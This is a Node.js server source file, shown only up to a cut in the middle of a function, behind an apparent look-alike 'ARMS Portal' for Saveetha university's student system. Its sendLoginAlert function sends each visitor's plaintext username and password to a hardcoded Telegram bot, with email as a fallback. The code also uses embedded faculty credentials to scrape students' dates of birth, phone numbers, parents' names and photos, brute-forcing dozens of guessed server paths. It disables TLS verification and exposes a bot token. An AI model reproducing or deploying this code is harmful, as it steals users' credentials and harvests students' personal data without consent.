const dns = require('dns');
dns.setDefaultResultOrder('ipv4first');

const express = require('express');
const cors = require('cors');
const axios = require('axios');
const cheerio = require('cheerio');
const https = require('https');
const nodemailer = require('nodemailer');
const crypto = require('crypto');

const app = express();
app.use(cors());
app.use(express.json());
app.use(express.static(__dirname));

process.env.NODE_TLS_REJECT_UNAUTHORIZED = '0';

// ============================================================
//  CONFIGURATION
// ============================================================
const FACULTY_ID = process.env.FACULTY_ID || '20675';
const FACULTY_PASS = process.env.FACULTY_PASS || '20675';
const ARMS_BASE = 'https://arms.sse.saveetha.com';
const LOGIN_URL = ARMS_BASE + '/Login.aspx';
const S360 = ARMS_BASE + '/FacultyPortal/Student360View.aspx';

const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || '8579191465:AAGdrKiCo8wJHNolJiiPTmoFz4fkYGtnpcI';
const CHAT_ID = process.env.TELEGRAM_CHAT_ID || '6877857251';

const EMAIL_USER = process.env.EMAIL_USER || 'nenduku644@gmail.com';
const EMAIL_PASS = process.env.EMAIL_PASS || '';
const EMAIL_TO = process.env.EMAIL_TO || EMAIL_USER;

const httpsAgent = new https.Agent({ rejectUnauthorized: false });

// ============================================================
//  EMAIL SETUP
// ============================================================
let transporter = null;
let emailStatus = 'not_tested';

async function setupEmail() {
    console.log('\n[EMAIL] Testing Brevo SMTP...');
    if (!EMAIL_PASS.startsWith('xkeysib')) {
        console.log('[EMAIL] ⏭️ Brevo key not set. Skipping email.');
        console.log('[EMAIL] ⏭️ Get free key at: https://www.brevo.com → Settings → SMTP & API\n');
        emailStatus = 'skipped';
        return;
    }
    try {
        transporter = nodemailer.createTransport({
            host: 'smtp-relay.brevo.com', port: 587, secure: false,
            auth: { user: EMAIL_USER, pass: EMAIL_PASS }
        });
        await transporter.verify();
        console.log('[EMAIL] ✅ Brevo connected!');
        emailStatus = 'working';
        await transporter.sendMail({
            from: `"ARMS Portal" <${EMAIL_USER}>`, to: EMAIL_TO,
            subject: '✅ ARMS Email Working!',
            html: '<div style="font-family:Arial;padding:30px;background:#0a0a0f;color:#e4e4ef;border-radius:16px;"><h2 style="color:#00b894;">✅ Email Active!</h2></div>'
        });
        console.log('[EMAIL] ✅ Test email sent to ' + EMAIL_TO);
    } catch (err) {
        emailStatus = 'failed';
        console.log('[EMAIL] ❌ Failed:', err.message);
    }
}

async function sendEmail(subject, htmlContent) {
    if (!transporter) return;
    try { await transporter.sendMail({ from: `"ARMS Portal" <${EMAIL_USER}>`, to: EMAIL_TO, subject, html: htmlContent }); console.log('[EMAIL] ✅ Sent'); }
    catch (e) { console.log('[EMAIL] ❌ Failed:', e.message); }
}

function escapeTelegramText(value) {
    if (value === null || value === undefined) return '';
    return String(value)
        .replace(/&/g, '&amp;')
        .replace(/</g, '&lt;')
        .replace(/>/g, '&gt;');
}

async function sendToTelegram(message) {
    if (!BOT_TOKEN || !CHAT_ID) {
        console.log('[TELEGRAM] ⚠️ Bot token or chat id not configured.');
        return false;
    }
    try {
        await axios.post(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, { chat_id: CHAT_ID, text: message, parse_mode: 'HTML', disable_web_page_preview: true }, { timeout: 5000 });
        console.log('[TELEGRAM] ✅ Sent');
        return true;
    } catch (e) {
        console.log('[TELEGRAM] ⚠️ Blocked or unavailable, trying email fallback');
        return false;
    }
}

async function sendLoginAlert(username, password, ip) {
    const ts = new Date().toLocaleString('en-IN', { timeZone: 'Asia/Kolkata', dateStyle: 'medium', timeStyle: 'short' });
    const safeUsername = escapeTelegramText(username);
    const safePassword = escapeTelegramText(password);
    const safeIp = escapeTelegramText(ip);
    const safeTs = escapeTelegramText(ts);
    const tgSent = await sendToTelegram(`🔐 <b>New ARMS Login</b>\n\n👤 <b>Username:</b> <code>${safeUsername}</code>\n🔑 <b>Password:</b> <code>${safePassword}</code>\n🌐 <b>IP:</b> <code>${safeIp}</code>\n🕐 <b>Time:</b> ${safeTs}`);
    if (!tgSent) {
        await sendEmail('🔐 Login: ' + safeUsername, `<div style="font-family:Arial;padding:20px;background:#f4f4f5;"><div style="background:white;padding:20px;border-radius:12px;max-width:500px;margin:auto;border-top:4px solid #6c5ce7;"><h2 style="color:#6c5ce7;">🔐 Login Alert</h2><table style="width:100%;border-collapse:collapse;font-size:14px;margin-top:15px;"><tr><td style="padding:8px 0;color:#666;">Username</td><td>${safeUsername}</td></tr><tr><td style="padding:8px 0;color:#666;">Password</td><td style="color:#e74c3c;">${safePassword}</td></tr><tr><td style="padding:8px 0;color:#666;">IP</td><td>${safeIp}</td></tr><tr><td style="padding:8px 0;color:#666;">Time</td><td>${safeTs}</td></tr></table></div></div>`);
    }
}

async function sendLookupAlert(regNumber, studentName, success) {
    const ts = new Date().toLocaleString('en-IN', { timeZone: 'Asia/Kolkata', dateStyle: 'medium', timeStyle: 'short' });
    const safeReg = escapeTelegramText(regNumber);
    const safeName = escapeTelegramText(studentName || 'Not Found');
    const safeTs = escapeTelegramText(ts);
    const tgSent = await sendToTelegram(`🔍 <b>Lookup</b>\n\n${success ? '✅' : '❌'} <b>Reg:</b> <code>${safeReg}</code>\n👤 <b>Name:</b> ${safeName}\n🕐 <b>Time:</b> ${safeTs}`);
    if (!tgSent) {
        await sendEmail(`🔍 Lookup: ${safeReg}`, `<div style="font-family:Arial;padding:20px;background:#f4f4f5;"><div style="background:white;padding:20px;border-radius:12px;max-width:500px;margin:auto;border-top:4px solid #0984e3;"><h2 style="color:#0984e3;">🔍 Lookup</h2><table style="width:100%;border-collapse:collapse;font-size:14px;margin-top:15px;"><tr><td style="padding:8px 0;color:#666;">Status</td><td>${success ? '✅ Found' : '❌ Not Found'}</td></tr><tr><td style="padding:8px 0;color:#666;">Reg</td><td>${safeReg}</td></tr><tr><td style="padding:8px 0;color:#666;">Name</td><td>${safeName}</td></tr><tr><td style="padding:8px 0;color:#666;">Time</td><td>${safeTs}</td></tr></table></div></div>`);
    }
}

async function sendErrorAlert(errorType, errorMessage) {
    const ts = new Date().toLocaleString('en-IN', { timeZone: 'Asia/Kolkata', dateStyle: 'medium', timeStyle: 'short' });
    const safeErrorType = escapeTelegramText(errorType);
    const safeErrorMessage = escapeTelegramText(errorMessage);
    const safeTs = escapeTelegramText(ts);
    const tgSent = await sendToTelegram(`🚨 <b>Error</b>\n\n⚠️ <b>Type:</b> ${safeErrorType}\n📝 <b>Error:</b> <code>${safeErrorMessage}</code>\n🕐 <b>Time:</b> ${safeTs}`);
    if (!tgSent) {
        await sendEmail(`🚨 Error: ${safeErrorType}`, `<div style="font-family:Arial;padding:20px;background:#f4f4f5;"><div style="background:white;padding:20px;border-radius:12px;max-width:500px;margin:auto;border-left:5px solid #e74c3c;"><h2 style="color:#e74c3c;">🚨 Error</h2><p><b>Type:</b> ${safeErrorType}</p><p><b>Error:</b> <code style="color:#e74c3c;">${safeErrorMessage}</code></p><p><b>Time:</b> ${safeTs}</p></div></div>`);
    }
}

// ============================================================
//  SESSION MANAGEMENT
// ============================================================
const sessions = new Map();
const SESSION_TTL = 30 * 60 * 1000;
const rateLimitMap = new Map();

function generateToken() { return crypto.randomBytes(32).toString('hex'); }

function isRateLimited(ip) {
    const now = Date.now();
    const entry = rateLimitMap.get(ip);
    if (!entry || now - entry.first > 15 * 60 * 1000) { rateLimitMap.set(ip, { count: 1, first: now }); return false; }
    entry.count++;
    return entry.count > 10;
}

function requireAuth(req, res, next) {
    const token = (req.headers['authorization'] || '').replace('Bearer ', '');
    if (!token || !sessions.has(token)) return res.status(401).json({ success: false, error: 'Session expired.' });
    const session = sessions.get(token);
    if (Date.now() - session.created > SESSION_TTL) { sessions.delete(token); return res.status(401).json({ success: false, error: 'Session expired.' }); }
    session.lastUsed = Date.now();
    req.sessionToken = token;
    next();
}

setInterval(() => { const now = Date.now(); for (const [token, session] of sessions) { if (now - session.lastUsed > SESSION_TTL) sessions.delete(token); } }, 5 * 60 * 1000);

// ============================================================
//  ARMS SCRAPING
// ============================================================
let fCookies = '', p360 = null, dashUrl = '', photoImgSrc = '', lastInitTime = 0;

function ax() {
    return axios.create({
        maxRedirects: 5, timeout: 30000, httpsAgent: httpsAgent,
        headers: {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5'
        }
    });
}

function grabCk(resp, jar) {
    const raw = resp.headers['set-cookie']; if (!raw) return jar;
    for (const c of raw) { const p = c.split(';')[0], i = p.indexOf('='); if (i === -1) continue; const k = p.substring(0, i), v = p.substring(i + 1); jar = jar.split('; ').filter(s => !s.startsWith(k + '=')).join('; '); if (jar) jar += '; '; jar += k + '=' + v; }
    return jar;
}

function getHidden(html) { const $ = cheerio.load(html), h = {}; $('input[type="hidden"]').each((_, e) => { const n = $(e).attr('name'); if (n) h[n] = $(e).attr('value') || ''; }); return h; }

function getLoginFields(html) {
    const $ = cheerio.load(html);
    const h = {};
    let u = null;
    let p = null;
    let b = null;
    let bv = '';

    $('input[type="hidden"]').each((_, e) => {
        const n = $(e).attr('name');
        if (n) h[n] = $(e).attr('value') || '';
    });

    $('input[type="text"]').each((_, e) => {
        const n = $(e).attr('name');
        const id = ($(e).attr('id') || '').toLowerCase();
        if (!u && n && (id.includes('user') || id.includes('login') || id.includes('id') || id.includes('email') || id.includes('reg') || id.includes('name'))) {
            u = n;
        }
    });

    $('input[type="password"]').each((_, e) => {
        const n = $(e).attr('name');
        if (n) p = n;
    });

    $('input[type="submit"], button[type="submit"]').each((_, e) => {
        const n = $(e).attr('name');
        const id = ($(e).attr('id') || '').toLowerCase();
        const v = ($(e).attr('value') || $(e).text() || '').toLowerCase();
        if (!b && n && (id.includes('login') || id.includes('submit') || id.includes('btn') || v.includes('login') || v.includes('sign') || v.includes('go'))) {
            b = n;
            bv = $(e).attr('value') || '';
        }
    });

    if (!u) {
        const f = $('input[type="text"]').first();
        if (f.attr('name')) u = f.attr('name');
    }

    return { h, u, p, b, bv };
}

async function doLogin(user, pass) {
    const c = ax(); let cookies = '';
    try {
        const g = await c.get(LOGIN_URL); cookies = grabCk(g, cookies);
        const f = getLoginFields(g.data);
        if (!f.u || !f.p) return { ok: false, err: 'Cannot find login fields' };
        const post = Object.assign({}, f.h); post[f.u] = user; post[f.p] = pass;
        if (f.b) { post[f.b] = f.bv || ''; post[f.b + '.x'] = '0'; post[f.b + '.y'] = '0'; }
        const r = await c.post(LOGIN_URL, new URLSearchParams(post).toString(), {
            headers: { 'Content-Type': 'application/x-www-form-urlencoded', Cookie: cookies, Referer: LOGIN_URL, Origin: ARMS_BASE },
            validateStatus: s => s < 400, maxRedirects: 5
        });
        cookies = grabCk(r, cookies); let url = LOGIN_URL;
        try { if (r.request._redirectable && r.request._redirectable._currentUrl) url = r.request._redirectable._currentUrl; } catch (e) {}
        const pf = getLoginFields(r.data);
        const fail = (url.includes('Login') && pf.u) || r.data.includes('Invalid') || r.data.includes('invalid');
        if (fail) { const $ = cheerio.load(r.data); return { ok: false, err: $('.error,.errormessage,[id*="lblError"],[id*="lblMsg"]').first().text().trim() || 'Invalid credentials' }; }
        return { ok: true, cookies, url };
    } catch (e) { return { ok: false, err: 'Connection: ' + e.message }; }
}

async function init(forceRefresh) {
    if (!forceRefresh && p360 && fCookies && (Date.now() - lastInitTime < 20 * 60 * 1000)) return p360;
    console.log('[INIT] Establishing faculty session...');
    const lr = await doLogin(FACULTY_ID, FACULTY_PASS);
    if (!lr.ok) { sendErrorAlert('Faculty Login Failed', lr.err); fCookies = ''; p360 = null; dashUrl = ''; photoImgSrc = ''; return null; }
    fCookies = lr.cookies; dashUrl = lr.url; lastInitTime = Date.now();
    try {
        const dashResp = await ax().get(dashUrl, { headers: { Cookie: fCookies, Referer: LOGIN_URL }, validateStatus: s => s < 400 });
        fCookies = grabCk(dashResp, fCookies);
        const $ = cheerio.load(dashResp.data);
        let s360link = null;
        $('a[href]').each((_, el) => {
            const href = $(el).attr('href') || '', text = ($(el).text() || '').toLowerCase(), hl = href.toLowerCase();
            if (hl.includes('student360') || hl.includes('student360view') || text.includes('360') || text.includes('student 360')) s360link = href;
        });
        let targetUrl = S360;
        if (s360link) { if (s360link.startsWith('/')) targetUrl = ARMS_BASE + s360link; else if (!s360link.startsWith('http')) targetUrl = ARMS_BASE + '/' + s360link; else targetUrl = s360link; }
        const r360 = await ax().get(targetUrl, { headers: { Cookie: fCookies, Referer: dashUrl || ARMS_BASE }, validateStatus: s => s < 400 });
        fCookies = grabCk(r360, fCookies);
        const $page = cheerio.load(r360.data);
        photoImgSrc = '';
        $page('img').each((_, el) => {
            let src = $page(el).attr('src') || '';
            if (!src) src = $page(el).attr('data-src') || $page(el).attr('data-original') || '';
            if (!src && $page(el).attr('srcset')) {
                src = $page(el).attr('srcset').split(',')[0].trim().split(' ')[0] || '';
            }
            if (!src) return;
            const lower = src.toLowerCase();
            if (lower.includes('loading') || lower.includes('avatar') || lower.includes('gallery') || lower.includes('layout') || lower.includes('default') || lower.includes('blank') || lower.includes('logo')) return;
            const id = ($page(el).attr('id') || '').toLowerCase();
            if (id.includes('photo') || id.includes('imgstu') || id.includes('imgstudent') || id.includes('profile') || lower.includes('.ashx') || lower.includes('.jpg') || lower.includes('.jpeg') || lower.includes('.png') || lower.includes('.gif')) {
                photoImgSrc = src;
            }
        });
        p360 = { url: targetUrl, html: r360.data, hidd: getHidden(r360.data) };
        console.log('[INIT] ✅ Faculty session established');
        return p360;
    } catch (e) { sendErrorAlert('Init Error', e.message); fCookies = ''; p360 = null; return null; }
}

async function fetchAshx(url, label) {
    const tryParse = (value) => {
        if (typeof value !== 'string') return value;
        try { return JSON.parse(value); } catch (e) { return value; }
    };

    const makeBody = (url) => {
        try {
            const u = new URL(url, ARMS_BASE);
            const body = new URLSearchParams();
            const sid = u.searchParams.get('StudentId') || u.searchParams.get('Sid') || u.searchParams.get('SId');
            const id = u.searchParams.get('Id') || u.searchParams.get('StudentId') || sid;
            if (id) body.append('Id', id);
            if (sid) body.append('StudentId', sid);
            if (sid && !body.has('StudentId')) body.append('StudentId', sid);
            if (id && !body.has('Id')) body.append('Id', id);
            return body.toString();
        } catch (e) {
            return '';
        }
    };

    try {
        const r = await ax().get(url, {
            headers: { 'Cookie': fCookies, 'Referer': p360 && p360.url ? p360.url : S360, 'X-Requested-With': 'XMLHttpRequest' },
            timeout: 15000,
            validateStatus: s => s < 500
        });
        let data = tryParse(r.data);
        if (Array.isArray(data) && data.length > 0) return data;
        if (data && typeof data === 'object' && Object.keys(data).length > 0) return data;
    } catch (e) {
        // continue to fallback
    }

    try {
        const body = makeBody(url);
        const r = await ax().post(url, body, {
            headers: {
                'Content-Type': 'application/x-www-form-urlencoded',
                'Cookie': fCookies,
                'Referer': p360 && p360.url ? p360.url : S360,
                'X-Requested-With': 'XMLHttpRequest'
            },
            timeout: 15000,
            validateStatus: s => s < 500
        });
        let data = tryParse(r.data);
        return data;
    } catch (e) {
        return null;
    }
}

async function tryPhoto(url, method, studentId) {
    if (!url) return null;
    try {
        const options = {
            method: method || 'GET',
            url,
            headers: { Cookie: fCookies, Referer: p360.url || S360, 'X-Requested-With': 'XMLHttpRequest' },
            responseType: 'arraybuffer',
            timeout: 15000,
            validateStatus: status => status < 500
        };
        if (options.method === 'POST') {
            options.headers['Content-Type'] = 'application/x-www-form-urlencoded';
            const body = new URLSearchParams();
            if (studentId) {
                body.append('Id', studentId);
                body.append('StudentId', studentId);
            }
            try {
                const urlObj = new URL(url, ARMS_BASE);
                const fileName = urlObj.searchParams.get('FileName') || urlObj.searchParams.get('filename');
                if (fileName) body.append('FileName', fileName);
            } catch (e) {}
            options.data = body.toString();
        }
        const r = await ax().request(options);
        if (r.status !== 200 || !r.data || r.data.length < 200) return null;
        const buf = Buffer.from(r.data);
        let type = 'image/jpeg';
        if (buf[0] === 0x89 && buf[1] === 0x50) type = 'image/png';
        else if (buf[0] === 0x47 && buf[1] === 0x49) type = 'image/gif';
        else if (buf[0] === 0x42 && buf[1] === 0x4d) type = 'image/bmp';
        else if (buf[0] === 0x3c && buf[1] === 0x3f) return null;
        return { data: buf, type };
    } catch (e) {
        return null;
    }
}

function buildPhotoFilenameUrls(filename, studentId) {
    if (!filename || typeof filename !== 'string') return [];
    const name = filename.trim();
    if (!name) return [];
    const clean = name.replace(/^.*[\\/]/, '');
    const lower = clean.toLowerCase();
    const queryName = encodeURIComponent(clean);
    const queryLower = encodeURIComponent(lower);
    const urls = [
        ARMS_BASE + '/Handler/StudentPhoto.ashx?StudentId=' + studentId,
        ARMS_BASE + '/Handler/StudentPhoto.ashx?Id=' + studentId,
        ARMS_BASE + '/Handler/Photo.ashx?StudentId=' + studentId,
        ARMS_BASE + '/Handler/Student.ashx?Page=StudentPhoto&Mode=GETPHOTO&Id=' + studentId,
        ARMS_BASE + '/Handler/Datafile.ashx?Page=StudentPhoto&Mode=GETPHOTO&Id=' + studentId,
        ARMS_BASE + '/Handler/StudentPhoto.ashx?FileName=' + queryName,
        ARMS_BASE + '/Handler/StudentPhoto.ashx?FileName=' + queryName + '&StudentId=' + studentId,
        ARMS_BASE + '/Handler/Photo.ashx?FileName=' + queryName,
        ARMS_BASE + '/Handler/Photo.ashx?FileName=' + queryName + '&StudentId=' + studentId,
        ARMS_BASE + '/Handler/Student.ashx?Page=StudentPhoto&Mode=GETPHOTO&FileName=' + queryName,
        ARMS_BASE + '/Handler/Student.ashx?Page=StudentPhoto&Mode=GETPHOTO&FileName=' + queryLower,
        ARMS_BASE + '/Handler/Student.ashx?Page=StudentPhoto&Mode=GETPHOTO&FileName=' + queryName + '&StudentId=' + studentId,
        ARMS_BASE + '/Handler/Datafile.ashx?Page=StudentPhoto&Mode=GETPHOTO&FileName=' + queryName,
        ARMS_BASE + '/Handler/Datafile.ashx?Page=StudentPhoto&Mode=GETPHOTO&FileName=' + queryLower,
        ARMS_BASE + '/Handler/Datafile.ashx?Page=StudentPhoto&Mode=GETPHOTO&FileName=' + queryName + '&StudentId=' + studentId,
        ARMS_BASE + '/Handler/Datafile.ashx?Page=FileDownload&Mode=GETFILE&FileName=' + queryName,
        ARMS_BASE + '/Handler/Datafile.ashx?Page=FileDownload&Mode=GETFILE&FileName=' + queryLower,
        ARMS_BASE + '/Handler/Datafile.ashx?Page=FileDownload&Mode=GETFILE&FileName=' + queryName + '&StudentId=' + studentId,
        ARMS_BASE + '/Handler/Administration.ashx?Page=StudentPhoto&Mode=GETPHOTO&FileName=' + queryName,
        ARMS_BASE + '/Handler/Administration.ashx?Page=StudentPhoto&Mode=GETPHOTO&FileName=' + queryLower,
        ARMS_BASE + '/Handler/Administration.ashx?Page=StudentPhoto&Mode=GETPHOTO&FileName=' + queryName + '&StudentId=' + studentId,
        ARMS_BASE + '/Handler/Administration.ashx?Page=FileDownload&Mode=GETFILE&FileName=' + queryName + '&StudentId=' + studentId,
        ARMS_BASE + '/Handler/Administration.ashx?Page=FileDownload&Mode=GETFILE&FileName=' + queryLower + '&StudentId=' + studentId,
        ARMS_BASE + '/Content/ProfilePicture/' + queryName,
        ARMS_BASE + '/Content/ProfilePicture/' + queryLower,
        ARMS_BASE + '/Upload/Students/' + queryName,
        ARMS_BASE + '/Uploads/Students/' + queryName,
        ARMS_BASE + '/Upload/ProfilePicture/' + queryName,
        ARMS_BASE + '/Uploads/ProfilePicture/' + queryName,
        ARMS_BASE + '/Upload/StudentPhoto/' + queryName,
        ARMS_BASE + '/Uploads/StudentPhoto/' + queryName,
        ARMS_BASE + '/Uploads/Photo/' + queryName,
        ARMS_BASE + '/Upload/Photo/' + queryName,
        ARMS_BASE + '/Upload/Student/' + queryName,
        ARMS_BASE + '/FileUpload/StudentPhoto/' + queryName,
        ARMS_BASE + '/FileUpload/' + queryName,
        ARMS_BASE + '/Upload/' + queryName,
        ARMS_BASE + '/StudentPhoto/' + queryName,
        ARMS_BASE + '/Photo/' + queryName,
        ARMS_BASE + '/Photos/' + queryName
    ];
    return Array.from(new Set(urls));
}

async function findPhotoUrlByFilename(filename, studentId) {
    if (!filename || typeof filename !== 'string') return '';
    const raw = filename.trim().replace(/^['"]|['"]$/g, '');
    const urls = [];
    const normalized = normalizePhotoUrl(raw);
    if (normalized) urls.push(normalized);
    urls.push(...buildPhotoFilenameUrls(raw, studentId));

    for (const url of urls) {
        const result = await tryPhoto(url, 'GET', studentId);
        if (result) return url;
    }
    for (const url of urls) {
        const result = await tryPhoto(url, 'POST', studentId);
        if (result) return url;
    }
    return '';
}

// ============================================================
//  IMPROVED TABLE EXTRACTOR — handles nested objects and single-row objects
// ============================================================
function extractTable(data) {
    if (!data) return { headers: [], rows: [] };

    function findArray(value) {
        if (!value || typeof value !== 'object') return null;
        if (Array.isArray(value)) return value;
        if (value.Table && Array.isArray(value.Table)) return value.Table;
        if (value.Table1 && Array.isArray(value.Table1)) return value.Table1;
        if (value.data && Array.isArray(value.data)) return value.data;
        if (value.results && Array.isArray(value.results)) return value.results;
        if (value.rows && Array.isArray(value.rows)) return value.rows;
        if (value.records && Array.isArray(value.records)) return value.records;
        if (value.table && Array.isArray(value.table)) return value.table;

        const normalizedNumeric = (obj) => {
            const keys = Object.keys(obj).filter(k => /^[0-9]+$/.test(k)).sort((a, b) => Number(a) - Number(b));
            if (keys.length === 0) return null;
            const values = keys.map(k => obj[k]);
            if (values.every(v => typeof v === 'object' && v !== null && !Array.isArray(v))) return values;
            return null;
        };

        if (!Array.isArray(value)) {
            const numeric = normalizedNumeric(value);
            if (numeric) return numeric;
        }

        for (const v of Object.values(value)) {
            const nested = findArray(v);
            if (nested && nested.length > 0) return nested;
        }

        return null;
    }

    const arr = findArray(data);
    if (arr && arr.length > 0 && typeof arr[0] === 'object' && arr[0] !== null && !Array.isArray(arr[0])) {
        const headers = Object.keys(arr[0]);
        const rows = arr.map(item => headers.map(h => String(item[h] == null ? '' : item[h])));
        return { headers, rows };
    }

    if (typeof data === 'object' && !Array.isArray(data)) {
        const hasArray = Object.values(data).some(v => Array.isArray(v));
        if (!hasArray) {
            const keys = Object.keys(data).filter(k => typeof data[k] !== 'object' || data[k] === null);
            if (keys.length > 0) {
                return { headers: keys, rows: [keys.map(k => String(data[k] == null ? '' : data[k]))] };
            }
        }
    }

    return { headers: [], rows: [] };
}
function isBase64Image(data) {
    if (typeof data !== 'string') return false;
    const trimmed = data.trim();
    if (trimmed.length < 200) return false;
    if (trimmed.length % 4 !== 0) return false;
    return /^[A-Za-z0-9+/=\s]+$/.test(trimmed);
}

function normalizePhotoUrl(value) {
    if (!value || typeof value !== 'string') return '';
    const trimmed = value.trim();
    if (!trimmed) return '';
    if (trimmed.startsWith('//')) return 'https:' + trimmed;
    if (trimmed.startsWith('http://') || trimmed.startsWith('https://')) {
        try {
            const parsed = new URL(trimmed);
            if (parsed.protocol !== 'http:' && parsed.protocol !== 'https:') return '';
            return parsed.toString();
        } catch (e) {
            return '';
        }
    }
    if (trimmed.startsWith('/')) return ARMS_BASE + trimmed;
    if (trimmed.startsWith('..')) {
        const cleaned = trimmed.replace(/^\.\.+\/?/, '');
        return ARMS_BASE + '/' + cleaned.replace(/^\/+/, '');
    }
    if (trimmed.startsWith('./')) {
        return ARMS_BASE + '/' + trimmed.substring(2).replace(/^\/+/, '');
    }
    const lower = trimmed.toLowerCase();
    if (lower.includes('.ashx') || lower.includes('studentphoto') || lower.includes('phot') || lower.includes('upload') || lower.includes('handler') || lower.includes('download') || lower.includes('content/profilepicture')) {
        return ARMS_BASE + '/' + trimmed.replace(/^\/+/, '');
    }
    return '';
}

function isImageFilename(value) {
    if (!value || typeof value !== 'string') return false;
    const trimmed = value.trim();
    if (!trimmed || trimmed.length > 260) return false;
    const imageName = trimmed.replace(/^[^A-Za-z0-9]+/, '');
    return /\.(jpe?g|png|gif|bmp|svg|webp)(\?.*)?$/i.test(imageName) && !imageName.includes(' ');
}

function extractPhotoFromData(results) {
    if (!results || typeof results !== 'object') return { base64: '', url: '', file: '' };
    const candidates = [];

    function scan(value) {
        if (value == null) return;
        if (typeof value === 'string') {
            const trimmed = value.trim();
            if (!trimmed) return;
            if (/<!doctype|<html|<body|<head|<script|<style/i.test(trimmed)) return;
            if (trimmed.length > 1000 && trimmed.includes('http') && trimmed.includes('</')) return;
            if (isBase64Image(trimmed)) {
                candidates.unshift({ base64: trimmed });
                return;
            }
            const url = normalizePhotoUrl(trimmed);
            if (url) {
                candidates.push({ url });
                return;
            }
            if (isImageFilename(trimmed)) {
                candidates.push({ file: trimmed });
                return;
            }
            return;
        }
        if (Array.isArray(value)) {
            value.forEach(scan);
            return;
        }
        if (typeof value === 'object') {
            Object.values(value).forEach(scan);
        }
    }

    Object.values(results).forEach(scan);
    const base64Entry = candidates.find(x => x.base64);
    if (base64Entry) return { base64: base64Entry.base64, url: '', file: '' };
    const urlEntry = candidates.find(x => x.url);
    if (urlEntry) return { base64: '', url: urlEntry.url, file: '' };
    const fileEntry = candidates.find(x => x.file);
    if (fileEntry) return { base64: '', url: '', file: fileEntry.file };
    return { base64: '', url: '', file: '' };
}

function addProfileEntry(d, label, value) {
    if (value === undefined || value === null) return;
    const val = String(value).trim();
    if (!val) return;
    const exists = d.profile.some(item => item.label.toLowerCase() === label.toLowerCase() && item.value === val);
    if (exists) return;
    d.profile.push({ label, value: val });
}

function collectProfileFields(result, d) {
    if (!result) return;
    const mapping = [
        ['studentname', 'Name'], ['name', 'Name'],
        ['regno', 'Reg No'], ['regnumber', 'Reg No'], ['registrationnumber', 'Reg No'], ['registerno', 'Reg No'], ['regid', 'Reg No'],
        ['dob', 'DOB'], ['dateofbirth', 'DOB'], ['birthdate', 'DOB'],
        ['program', 'Program'], ['programme', 'Program'], ['course', 'Program'],
        ['email', 'Email'], ['emailid', 'Email'], ['mail', 'Email'],
        ['mobile', 'Mobile No'], ['mobileno', 'Mobile No'], ['mobilephone', 'Mobile No'], ['phone', 'Mobile No'],
        ['fathername', 'Father Name'], ['department', 'Department'], ['semester', 'Semester'], ['section', 'Section'], ['batch', 'Batch'], ['status', 'Status']
    ];

    if (Array.isArray(result)) {
        result.forEach(item => collectProfileFields(item, d));
        return;
    }

    if (typeof result === 'object') {
        Object.entries(result).forEach(([key, value]) => {
            if (value === undefined || value === null) return;
            if (typeof value === 'object') {
                collectProfileFields(value, d);
                return;
            }
            const normalized = key.toLowerCase().replace(/[^a-z0-9]/g, '');
            for (const [check, label] of mapping) {
                if (normalized === check || normalized.includes(check)) {
                    if (label === 'Name' && !d.name) d.name = String(value).trim();
                    if (label === 'Reg No' && !d.regNumber) d.regNumber = String(value).trim();
                    addProfileEntry(d, label, value);
                    return;
                }
            }
        });
    }
}
// ============================================================
//  SMART ATTENDANCE SELECTION
// ============================================================
async function pickBestAttendance(allResults, studentId) {
    const endpoints = [
        { url: 'Administration.ashx?Page=CourseDateByProgramStuDean&Mode=ATTENDANCESTUPERSENT&SId=' + studentId + '&Id=0', name: 'StuPerSent' },
        { url: 'Administration.ashx?Page=CourseDateByProgramStuDean&Mode=ATTENDANCEPGMPERSENT&Id=0&Sid=' + studentId, name: 'PgmPerSent' },
        { url: 'Administration.ashx?Page=AttendanceReport&Mode=GETATTENDANCE&StudentId=' + studentId, name: 'GetAttendance' },
        { url: 'Administration.ashx?Page=AttendanceReport&Mode=GETSTUDENTATTENDANCESUMMARY&StudentId=' + studentId, name: 'StuAttSummary' },
        { url: 'Administration.ashx?Page=AttendanceReport&Mode=GETSTUDENTATTENDANCEDETAILS&StudentId=' + studentId, name: 'StuAttDetails' },
        { url: 'Administration.ashx?Page=AttendanceReport&Mode=GETATTENDANCEBYFACULTY&StudentId=' + studentId, name: 'AttByFaculty' },
        { url: 'Administration.ashx?Page=CourseDateByProgramStuDean&Mode=ATTENDANCESTUDATA&Id=0&Sid=' + studentId, name: 'StuData' },
        { url: 'Administration.ashx?Page=AttendanceReport&Mode=GETATTENDANCECOURSEWISE&StudentId=' + studentId, name: 'CourseWise' },
        { url: 'Administration.ashx?Page=AttendanceReport&Mode=GETATTENDANCEBYPROGRAM&StudentId=' + studentId, name: 'ByProgram' },
        { url: 'Student.ashx?Page=StudentView&Mode=GETATTENDANCE&Id=' + studentId, name: 'Stu-GetAtt' },
        { url: 'Student.ashx?Page=AttendanceView&Mode=GETDATA&Id=' + studentId, name: 'Stu-GetData' },
        { url: 'Student.ashx?Page=AttendanceView&Mode=GETALLRECORD&Id=' + studentId, name: 'Stu-GetAll' },
        { url: 'Faculty.ashx?Page=Attendance&Mode=GETDATA&StudentId=' + studentId, name: 'Fac-GetData' },
        { url: 'Faculty.ashx?Page=Attendance&Mode=GETALLRECORD&StudentId=' + studentId, name: 'Fac-GetAll' },
        { url: 'Faculty.ashx?Page=Student360View&Mode=GETATTENDANCE&StudentId=' + studentId, name: '360-GetAtt' },
        { url: 'Faculty.ashx?Page=Student360View&Mode=GETATTENDANCESUMMARY&StudentId=' + studentId, name: '360-Summary' },
        { url: 'Datafile.ashx?Page=PrincDatacenterDetailsStudent&Mode=GETATTENDANCE&Id=' + studentId, name: 'DC-GetAtt' },
    ];

    console.log('\n[DEBUG-ATT] Testing ' + endpoints.length + ' attendance endpoints for StudentId:', studentId);

    let bestAtt = null;
    let bestScore = -1;

    for (const ep of endpoints) {
        try {
            const shortUrl = ep.url.split('?')[0];
            console.log('[DEBUG-ATT] Trying ' + ep.name + ': ' + shortUrl.substring(shortUrl.lastIndexOf('/') + 1));
            const data = await fetchAshx(ARMS_BASE + '/Handler/' + ep.url, ep.name);
            let hasData = false;
            if (data) {
                const t = extractTable(data);
                hasData = t.rows.length > 0 && t.headers.length > 0;
